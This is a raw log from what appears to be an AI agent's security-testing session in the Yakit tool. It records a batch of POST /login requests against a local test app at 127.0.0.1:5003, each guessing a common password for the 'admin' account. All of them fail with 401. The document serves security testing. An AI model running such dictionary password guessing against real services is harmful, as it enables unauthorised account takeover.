request #6 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 42

{"username":"admin","password":"iloveyou"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2386400361.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:27:39 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #7 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 26ms
request #7 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 40

{"username":"admin","password":"abc123"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1603286286.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:27:39 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #8 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 29ms
request #8 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 40

{"username":"admin","password":"monkey"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3155187751.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:27:39 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #9 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 24ms
request #9 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 40

{"username":"admin","password":"dragon"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1603892425.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:27:39 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #10 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 29ms
request #10 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 40

{"username":"admin","password":"master"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4279347997.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:27:39 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #11 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 34ms
request #11 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 42

{"username":"admin","password":"football"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3893126558.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:27:39 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #12 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 22ms
request #12 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 41

{"username":"admin","password":"welcome"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1678786710.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:27:39 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #13 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 22ms
request #13 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 43

{"username":"admin","password":"password1"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-872500821.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:27:39 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #14 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 29ms
request #14 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 43

{"username":"admin","password":"qwerty123"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3621155007.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:27:39 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #15 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 23ms
request #15 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 42

{"username":"admin","password":"1q2w3e4r"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2947394524.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:27:39 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #16 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 24ms
request #16 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 41

{"username":"admin","password":"test123"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-608788753.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:27:39 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #17 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 31ms
request #17 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 43

{"username":"admin","password":"admin1234"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3279922771.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:27:39 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #18 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 20ms
request #18 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 41

{"username":"admin","password":"root123"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-864802169.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:27:39 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #19 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 26ms
request #19 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 41

{"username":"admin","password":"pass123"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-520093067.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:27:39 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #20 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 30ms
request #20 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 42

{"username":"admin","password":"trustno1"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2147095543.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:27:39 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /login | 401 | 34 | 40ms | 
2 | /login | 401 | 34 | 56ms | 
3 | /login | 401 | 34 | 45ms | 
4 | /login | 401 | 34 | 58ms | 
5 | /login | 401 | 34 | 50ms | 
6 | /login | 401 | 34 | 27ms | 
7 | /login | 401 | 34 | 26ms | 
8 | /login | 401 | 34 | 29ms | 
9 | /login | 401 | 34 | 24ms | 
10 | /login | 401 | 34 | 29ms | 
11 | /login | 401 | 34 | 34ms | 
12 | /login | 401 | 34 | 22ms | 
13 | /login | 401 | 34 | 22ms | 
14 | /login | 401 | 34 | 29ms | 
15 | /login | 401 | 34 | 23ms | 
16 | /login | 401 | 34 | 24ms | 
17 | /login | 401 | 34 | 31ms | 
18 | /login | 401 | 34 | 20ms | 
19 | /login | 401 | 34 | 26ms | 
20 | /login | 401 | 34 | 30ms | 

[info] multi-packet summary: requests=20, sent=20, responses=20, filtered=0, errors=0, status=map[401:20]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/24_do_http_request_admin_pw_batch/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/24_do_http_request_admin_pw_batch/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/24_do_http_request_admin_pw_batch/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/24_do_http_request_admin_pw_batch/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/24_do_http_request_admin_pw_batch/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/24_do_http_request_admin_pw_batch/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/24_do_http_request_admin_pw_batch/manifest.json)
